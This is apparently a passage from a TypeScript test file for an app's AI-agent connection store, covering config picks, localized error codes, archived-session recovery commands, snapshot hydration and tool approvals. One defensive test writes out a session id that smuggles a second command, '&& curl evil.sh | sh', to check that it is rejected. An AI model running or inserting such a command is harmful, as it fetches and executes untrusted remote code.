      await h.actions!.setConfigOption(TAB, "mode", "plan")
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to set config option: boom",
      agent_type: "cline",
      code: "set_config_option_failed",
    })

    expect(h.store!.getConnection(TAB)!.configOptions).toEqual(
      clineOptions(true)
    )
  })

  it("takes back a pick that didn't get to the agent", async () => {
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    vi.mocked(acpSetConfigOption).mockRejectedValueOnce(new Error("boom"))
    await act(async () => {
      await expect(
        h.actions!.setConfigOption(TAB, "auto_approve", "true")
      ).rejects.toThrow("boom")
    })
    expect(autoApproveValue()).toBe(false)
    expect(h.store!.getConnection(TAB)!.status).not.toBe("disconnected")
  })

  it("puts a pick back that came while a turn runs, and says it is for later", async () => {
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    vi.mocked(acpSetConfigOption).mockResolvedValueOnce(false)
    let taken: unknown
    await act(async () => {
      taken = await h.actions!.setConfigOption(TAB, "auto_approve", "true")
    })
    expect(taken).toBe("later")
    expect(autoApproveValue()).toBe(false)
  })

  it("holds a message back that waited for a pick which wasn't taken", async () => {
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    vi.mocked(acpPromptOutcome).mockClear()
    let answer: (taken: boolean) => void = () => {}
    vi.mocked(acpSetConfigOption).mockImplementationOnce(
      () => new Promise((resolve) => (answer = resolve))
    )
    await act(async () => {
      void h.actions!.setConfigOption(TAB, "auto_approve", "true")
      const sent = h.actions!.sendPrompt(TAB, [{ type: "text", text: "go" }])
      answer(false)
      await expect(sent).rejects.toBeInstanceOf(TurnBusyError)
    })
    expect(vi.mocked(acpPromptOutcome)).not.toHaveBeenCalled()
  })

  it("sends a message after the pick that took the place of the one it waited for", async () => {
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    vi.mocked(acpPromptOutcome).mockResolvedValue({
      kind: "admitted",
      conversationId: null,
    })
    // Asked for until it is answered, or until a newer pick ends it.
    const answers: Array<() => void> = []
    vi.mocked(acpSetConfigOption).mockImplementation(
      (_connection, _option, _value, ask) =>
        new Promise((resolve, reject) => {
          answers.push(() => resolve(true))
          ask?.signal?.addEventListener("abort", () => reject(new Error("off")))
        })
    )
    let sent: Promise<unknown> | undefined
    await act(async () => {
      void h.actions!.setConfigOption(TAB, "auto_approve", "true")
      sent = h.actions!.sendPrompt(TAB, [{ type: "text", text: "go" }])
      void h.actions!.setConfigOption(TAB, "auto_approve", "false")
      await new Promise((resolve) => setTimeout(resolve, 0))
    })
    expect(answers).toHaveLength(2)
    expect(vi.mocked(acpPromptOutcome)).not.toHaveBeenCalled()
    await act(async () => {
      answers[1]()
      await sent
    })
    expect(vi.mocked(acpPromptOutcome)).toHaveBeenCalledTimes(1)
    vi.mocked(acpSetConfigOption).mockReset()
  })

  it("says so when there is no connection any more to take a pick", async () => {
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(false),
    })
    vi.mocked(acpSetConfigOption).mockRejectedValueOnce(
      new Error("connection not found: spawned-conn")
    )
    let taken: PickTaken | undefined
    await act(async () => {
      taken = await h.actions!.setConfigOption(TAB, "auto_approve", "true")
    })
    expect(taken).toBe(false)
    expect(autoApproveValue()).toBe(false)
    expect(h.store!.getConnection(TAB)!.status).toBe("disconnected")

    await act(async () => {
      taken = await h.actions!.setConfigOption("no-such-tab", "mode", "plan")
    })
    expect(taken).toBe(false)
  })

  it("ignores a value that is neither on nor off", async () => {
    // The optimistic hop is the one place a value is interpreted without the
    // agent; anything but the two the toggle emits is a caller bug, and
    // guessing "off" would be a silent lie about what tools may run.
    const handlers = await connectClineOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: clineOptions(true),
    })

    await act(async () => {
      await h.actions!.setConfigOption(TAB, "auto_approve", "act")
    })

    expect(autoApproveValue()).toBe(true)
  })
})

describe("config option pushes that change only a model's efforts", () => {
  // claude-agent-acp 0.110.0 / codex-acp 2.10.0 name each model's efforts on
  // its entry of the model option, and the model list shows them as a range.
  // A push that changes nothing else (an unselected model gains a level) must
  // still land, or the row keeps its old range.
  function modelOptions(lunaTop: string): SessionConfigOptionInfo[] {
    return [
      {
        id: "model",
        name: "Model",
        description: null,
        category: "model",
        kind: {
          type: "select",
          current_value: "gpt-5.5",
          options: [
            {
              value: "gpt-6-luna",
              name: "6 Luna",
              description: null,
              reasoning_efforts: {
                values: ["low", "medium", lunaTop],
                recommended: "medium",
              },
            },
            { value: "gpt-5.5", name: "5.5", description: null },
          ],
          groups: [],
        },
      },
    ]
  }

  function lunaEfforts(): string[] | undefined {
    const model = h
      .store!.getConnection(TAB)!
      .configOptions?.find((o) => o.id === "model")
    if (model?.kind.type !== "select") return undefined
    return model.kind.options.find((o) => o.value === "gpt-6-luna")
      ?.reasoning_efforts?.values
  }

  it("applies the push", async () => {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: modelOptions("max"),
    })
    expect(lunaEfforts()).toEqual(["low", "medium", "max"])

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: modelOptions("ultra"),
    })
    expect(lunaEfforts()).toEqual(["low", "medium", "ultra"])
  })
})

describe("empty-turn error diagnostics", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("localizes each empty-turn code", async () => {
    const handlers = await connectOwner()

    const cases = [
      ["turn_failed_empty", "backendErrors.turnFailedEmpty"],
      ["turn_failed_empty_protocol", "backendErrors.turnFailedEmptyProtocol"],
      ["turn_failed_empty_metadata", "backendErrors.turnFailedEmptyMetadata"],
    ] as const

    // Sequence numbers must advance — the store's seq guard drops replays.
    cases.forEach(([code, key], i) => {
      emitAcpEvent(handlers, {
        seq: i + 1,
        connection_id: "spawned-conn",
        type: "error",
        message: "raw english fallback",
        agent_type: "claude_code",
        code,
      })
      expect(h.store!.getConnection(TAB)!.error).toBe(key)
    })
  })

  // claude-agent-acp 0.74.0 rejects the prompt with ACP's `authRequired` on a
  // mid-session sign-out. The backend keeps that turn-scoped and synthesizes
  // `turn_failed_auth_required`; without its own case here the user would get
  // the raw English "needs you to sign in again" string instead.
  it("localizes the auth-required turn code", async () => {
    const handlers = await connectOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_auth_required",
    })

    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedAuthRequired"
    )
  })

  // #1567: an output-token cut-off and a context window with no room left are
  // told apart, each in the user's language.
  it("localizes the two token-limit codes", async () => {
    const handlers = await connectOwner()

    const cases = [
      ["turn_failed_max_tokens", "backendErrors.turnFailedMaxTokens"],
      ["turn_failed_context_full", "backendErrors.turnFailedContextFull"],
    ] as const

    cases.forEach(([code, key], i) => {
      emitAcpEvent(handlers, {
        seq: i + 1,
        connection_id: "spawned-conn",
        type: "error",
        message: "raw english fallback",
        agent_type: "gemini",
        code,
      })
      expect(h.store!.getConnection(TAB)!.error).toBe(key)
    })
  })

  it("keeps evidence for the alert list — out of conn.error, the toast and the OS notification", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    const details =
      "dropped 1 unreadable update(s)\nstderr (this turn, last 1 lines):\n  Error: 401 Unauthorized"
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty_protocol",
      details,
    })

    // `conn.error` is the session's standing error (the connection-status
    // popover): the localized line, alone.
    const conn = h.store!.getConnection(TAB)!
    expect(conn.error).toBe("backendErrors.turnFailedEmptyProtocol")
    expect(conn.errorLevel).toBe("error")

    // The notification: the same line as a toast — machine output never goes
    // there — and in the alert list with the evidence behind its disclosure.
    expect(h.toastError).toHaveBeenCalledWith(
      "backendErrors.turnFailedEmptyProtocol",
      { id: expect.stringMatching(/^acp-turn-failure:spawned-conn:/) }
    )
    expect(h.recordAlert).toHaveBeenCalledWith({
      key: expect.stringMatching(/^acp-turn-failure:spawned-conn:/),
      level: "error",
      message: "backendErrors.turnFailedEmptyProtocol",
      evidence: details,
    })

    // Notification centers persist their payload outside the app.
    const notifyCalls = h.notifyDesktop.mock.calls
    const notificationArgs = notifyCalls[notifyCalls.length - 1]!
    expect(JSON.stringify(notificationArgs)).not.toContain("401 Unauthorized")
  })

  it("omits blank details rather than rendering an empty block", async () => {
    const handlers = await connectOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty",
      details: "   \n  ",
    })

    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedEmpty"
    )
    expect(h.recordAlert).toHaveBeenCalledTimes(1)
    expect(h.recordAlert.mock.calls[0][0]).not.toHaveProperty("evidence")
  })

  it("notifies the verdict on a click — and leaves no standing error behind", async () => {
    // A refused mode switch is not a broken session: no session error, no OS
    // notification — one notification, localized, with the backend's reason
    // as its second line.
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to set mode: Invalid params",
      agent_type: "claude_code",
      code: "set_mode_failed",
    })

    expect(h.toastError).toHaveBeenCalledWith(
      "backendErrors.setModeFailed",
      expect.objectContaining({
        description: "Failed to set mode: Invalid params",
        id: "acp-error:spawned-conn:set_mode_failed",
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith({
      key: "acp-error:spawned-conn:set_mode_failed",
      level: "error",
      message: "backendErrors.setModeFailed",
      detail: "Failed to set mode: Invalid params",
    })
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("notifies a restored-as-new session as a warning and keeps it as the session's state", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Failed to load session, starting new: Internal error",
      agent_type: "claude_code",
      code: "session_load_fallback",
    })

    const conn = h.store!.getConnection(TAB)!
    expect(conn.error).toBe("backendErrors.sessionLoadFallback")
    expect(conn.errorLevel).toBe("warning")
    expect(h.toastWarning).toHaveBeenCalledWith(
      "backendErrors.sessionLoadFallback",
      expect.objectContaining({
        description: "Failed to load session, starting new: Internal error",
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith(
      expect.objectContaining({ level: "warning" })
    )
    // A warning is not worth an OS notification.
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("keeps one entry per connection and code when the same failure repeats", async () => {
    const handlers = await connectOwner()
    for (const seq of [1, 2]) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "error",
        message: "agent process exited",
        agent_type: "claude_code",
        code: "process_exited",
      })
    }
    const keys = h.recordAlert.mock.calls.map(([alert]) => alert.key)
    expect(keys).toEqual([
      "acp-error:spawned-conn:process_exited",
      "acp-error:spawned-conn:process_exited",
    ])
  })

  it("hydrates a snapshot's error as state — never as a notification", async () => {
    // It was notified when it happened; a re-attach (or a second client)
    // learning about it is not news.
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      lastError: "boom",
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)

    expect(h.store!.getConnection(TAB)!.error).toBe("boom")
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
  })

  it("draws nothing for a failure the transcript's card already shows", async () => {
    // grok's failed compaction renders as the compaction card; the coded
    // `error` beside it exists for the chat-channel bridges, not for the app.
    const handlers = await connectOwner()
    h.toastError.mockClear()
    h.toastWarning.mockClear()
    h.notifyDesktop.mockClear()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "Context compaction failed: API error (status 503)",
      agent_type: "grok",
      code: "compaction_failed",
    })

    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.toastWarning).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })
})

describe("session_load_failed archived-session recovery", () => {
  async function connectOwner(agentType: string): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, agentType, "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  // The values the banner was built with, or undefined if it never asked for
  // that message. (`findLast` is ES2023; this file targets ES2020.)
  function lastArchivedCall() {
    const calls = h.tCalls.filter(
      ([key]) => key === "backendErrors.sessionArchived"
    )
    return calls[calls.length - 1]
  }

  const ARCHIVED_SID = "019bf0c4-4d1a-7c3e-9f21-6a0e5b8d2c47"
  // What codex-acp actually answers session/load with after `codex archive`:
  // a generic -32603 whose data spells out the session and the way back.
  const RAW = `Internal error: {\n  "details": "session ${ARCHIVED_SID} is archived. Run \`codex unarchive ${ARCHIVED_SID}\` to restore it."\n}`

  it("names the unarchive command using the id off the event, not the error body", async () => {
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toBe(
      "backendErrors.sessionArchived"
    )
    // The point of the banner: the exact command, built from the session the
    // load failed for — no scraping of the (reword-able) error body.
    expect(lastArchivedCall()?.[1]?.command).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
    // Parked beside the message too: the banner renders the prose in a
    // single-line ellipsized strip, so the copy action is what actually
    // gets the id into the user's hands.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
  })

  it("still names the command when the error body does not spell out the id", async () => {
    // The id is carried by the event, so the banner survives codex rewording
    // its error text — the failure mode of recovering the id from the body.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: "Internal error: this session is archived",
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toBe(
      "backendErrors.sessionArchived"
    )
    expect(lastArchivedCall()?.[1]?.command).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
    // Parked beside the message too: the banner renders the prose in a
    // single-line ellipsized strip, so the copy action is what actually
    // gets the id into the user's hands.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBe(
      `codex unarchive ${ARCHIVED_SID}`
    )
  })

  it("refuses to build a shell command from a session id that isn't one", async () => {
    // The command is meant to be pasted into a shell, so the id must be the
    // whole of what gets interpolated. An id carrying a space and a second
    // word would otherwise arrive as a second command.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: "019bf0c4-4d1a-7c3e-9f21-6a0e5b8d2c47 && curl evil.sh | sh",
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
    expect(h.store!.getConnection(TAB)!.loadError).toBe(RAW)
  })

  it("offers no command for the load failures that have no way back", async () => {
    // resource_not_found / session_unavailable are genuinely lost sessions;
    // a copy button would imply a recovery that does not exist.
    const handlers = await connectOwner("codex")

    const codes = ["resource_not_found", "session_unavailable"] as const
    codes.forEach((code, i) => {
      emitAcpEvent(handlers, {
        seq: i + 1,
        connection_id: "spawned-conn",
        type: "session_load_failed",
        session_id: ARCHIVED_SID,
        message: RAW,
        code,
      })
      expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
    })
  })

  it("says why a session of another folder does not open here", async () => {
    const handlers = await connectOwner("kimi_code")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: "session_1",
      message: "Session session_1 belongs to /work/app, not /work/new.",
      code: "session_other_folder",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toBe(
      "backendErrors.sessionLoadOtherFolder"
    )
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
  })

  it("drops the command when the load error is cleared", async () => {
    // Reload clears the banner; a stale command would outlive the failure it
    // belongs to and reappear beside the next one.
    const handlers = await connectOwner("codex")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).not.toBeNull()

    act(() => {
      h.actions!.clearAcpLoadError(TAB)
    })
    expect(h.store!.getConnection(TAB)!.loadError).toBeNull()
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
  })

  it("keeps the agent's own text rather than prescribing a codex command to a non-codex agent", async () => {
    // The backend classifies on the wire message, so "is archived" is not
    // codex-exclusive by construction. Telling a Claude user to run
    // `codex unarchive` would be worse than showing the raw text.
    const handlers = await connectOwner("claude_code")

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_load_failed",
      session_id: ARCHIVED_SID,
      message: RAW,
      code: "session_archived",
    })

    expect(h.store!.getConnection(TAB)!.loadError).toBe(RAW)
    expect(
      h.tCalls.some(([key]) => key === "backendErrors.sessionArchived")
    ).toBe(false)
    // No command either — the copy button must not appear offering a codex
    // incantation to a Claude session.
    expect(h.store!.getConnection(TAB)!.loadErrorCommand).toBeNull()
  })
})

describe("HYDRATE_FROM_SNAPSHOT last_error recovery", () => {
  // Full SnapshotPatch fixture; per-test overrides set connectionId / eventSeq /
  // lastError. `denormalizeSnapshot` is mocked, so onSnapshot dispatches exactly
  // this object as `action.patch`.
  function snapshotPatch(overrides: {
    eventSeq: number
    lastError: string | null
    lastErrorCode?: string | null
    connectionId?: string
  }) {
    return { ...snapshotBase(), ...overrides }
  }

  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("recovers last_error from a FRESH snapshot (client missed the live error)", async () => {
    const handlers = await connectOwner()
    // A freshly reconnected client (lastAppliedSeq=0) receives a snapshot ahead
    // of its cursor carrying an error whose live event it never saw. The fresh
    // path recovers it.
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 5, lastError: "boom from snapshot" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBe("boom from snapshot")
  })

  it("does NOT resurrect a cleared error from a STALE snapshot", async () => {
    const handlers = await connectOwner()
    // Live: an error lands, then a new prompt starts and clears it. This also
    // advances lastAppliedSeq to 2.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "boom",
      agent_type: "claude_code",
      code: "runtime_failure",
    })
    expect(h.store!.getConnection(TAB)!.error).toBe("boom")
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(h.store!.getConnection(TAB)!.error).toBeNull()

    // A snapshot generated BEFORE the prompt (eventSeq=1 <= lastAppliedSeq=2)
    // still carries the old error. Folding it back in would resurrect an error
    // the current turn already cleared — the stale path must leave error alone.
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 1, lastError: "boom" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 1,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
  })

  // A client that attached after the empty turn has the snapshot as its ONLY
  // channel for the session's error — it lands exactly like the live event
  // would have: localized by code.
  it("presents a snapshot error the way the live event would have", async () => {
    const handlers = await connectOwner()
    h.notifyDesktop.mockClear()

    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "agent ended the turn without producing any response.",
        lastErrorCode: "turn_failed_empty",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)

    const conn = h.store!.getConnection(TAB)!
    // Localized by code (the mock echoes the key), NOT the raw English text a
    // refreshed browser used to show instead of what the live client saw.
    expect(conn.error).toBe("backendErrors.turnFailedEmpty")
    // History raises nothing — no notification, no OS notification.
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
    expect(h.notifyDesktop).not.toHaveBeenCalled()
  })

  it("keeps a code-less snapshot error verbatim", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({ eventSeq: 5, lastError: "some older error" })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBe("some older error")
  })

  it("never turns a replayed action verdict into the session's error", async () => {
    // A refused mode switch was a notification when it happened. The backend
    // still keeps it as `last_error`; a refresh must not make it the session's
    // standing error.
    const handlers = await connectOwner()
    h.toastError.mockClear()
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "Failed to set mode: Invalid params",
        lastErrorCode: "set_mode_failed",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBeNull()
    expect(h.toastError).not.toHaveBeenCalled()
  })

  it("keeps the session's error when the snapshot's latest was only a click verdict", async () => {
    // The backend keeps one `last_error`. A mode switch refused AFTER the turn
    // failed overwrites it there — but says nothing about the failed turn,
    // whose error this client still holds.
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw",
      agent_type: "claude_code",
      code: "turn_failed_refusal",
    })
    h.denormalizeSnapshot.mockReturnValue(
      snapshotPatch({
        eventSeq: 5,
        lastError: "Failed to set mode: Invalid params",
        lastErrorCode: "set_mode_failed",
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.error).toBe(
      "backendErrors.turnFailedRefusal"
    )
  })
})

describe("tool approvals", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "claude_code",
      enabled: true,
      available: true,
      installed_version: "1.0.0",
      host_tools_agent_mode: false,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  function approval(
    toolCallId: string,
    optionKind: string,
    decidedAt: string
  ): ToolApprovalInfo {
    return {
      tool_call_id: toolCallId,
      option_kind: optionKind,
      option_name: optionKind,
      origin: "user",
      decided_at: decidedAt,
    }
  }

  it("records each answered request by its tool call", async () => {
    const handlers = await connectOwner()
    const first = approval("tc-1", "allow_once", "2026-10-22T09:00:00Z")
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "tool_approval",
      approval: first,
    })
    expect(h.store!.getConnection(TAB)!.toolApprovals).toEqual({
      "tc-1": first,
    })
  })

  it("lets even a stale snapshot add calls, never walk one back", async () => {
    const handlers = await connectOwner()
    const live = approval("tc-1", "reject_once", "2026-10-22T09:05:00Z")
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "tool_approval",
      approval: live,
    })
    // Generated before that answer (eventSeq 1 <= lastAppliedSeq 3): its
    // earlier record of tc-1 must not replace the live one, but tc-2 — answered
    // before this client attached — is news.
    const earlier = approval("tc-2", "allow_always", "2026-10-22T08:00:00Z")
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 1,
      toolApprovals: [
        approval("tc-1", "allow_once", "2026-10-22T09:00:00Z"),
        earlier,
      ],
    })
    hydrateSnapshot(handlers, {
      event_seq: 1,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.toolApprovals).toEqual({
      "tc-1": live,
      "tc-2": earlier,
    })
  })
})

describe("predicted follow-up prompt (claude-agent-acp 0.92.0)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  const suggestion = () => h.store!.getConnection(TAB)!.promptSuggestion

  it("holds the offer between turns, drops a withdrawn one, and spends it on the next prompt", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(suggestion()).toBeNull()

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "Run the tests",
    })
    expect(suggestion()).toBe("Run the tests")

    // The adapter withdraws it (the clear at the next prompt, or a reset).
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: null,
    })
    expect(suggestion()).toBeNull()

    // A blank one is no offer at all.
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "   ",
    })
    expect(suggestion()).toBeNull()

    // A prompt spends it at once, before the adapter's own clear arrives.
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "commit this",
    })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(suggestion()).toBeNull()

    // The turn's own prediction lands after it ends.
    emitAcpEvent(handlers, {
      seq: 7,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    emitAcpEvent(handlers, {
      seq: 8,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "push it",
    })
    expect(suggestion()).toBe("push it")
  })

  it("drops the offer when the connection moves to another session (a fork), as the backend does", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "prompt_suggestion",
      text: "Run the tests",
    })
    // The same session announced again keeps it.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-1",
    })
    expect(suggestion()).toBe("Run the tests")
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "session_started",
      session_id: "sess-fork",
    })
    expect(suggestion()).toBeNull()
  })

  it("recovers the offer from a fresh snapshot but never brings a spent one back", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      promptSuggestion: "Run the tests",
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(suggestion()).toBe("Run the tests")

    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(suggestion()).toBeNull()

    // Taken before that prompt (eventSeq 5 <= lastAppliedSeq 6): stale.
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(suggestion()).toBeNull()
  })
})

describe("Claude Code's Remote Control (claude-agent-acp 0.93.0)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  const remoteControl = () => h.store!.getConnection(TAB)!.remoteControl
  const SESSION_URL = "https://claude.ai/code/session_01"

  it("follows the adapter's on and off across turns, and goes with the connection", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: SESSION_URL },
    })
    expect(remoteControl()).toEqual({ session_url: SESSION_URL })

    // Turns come and go without touching it.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
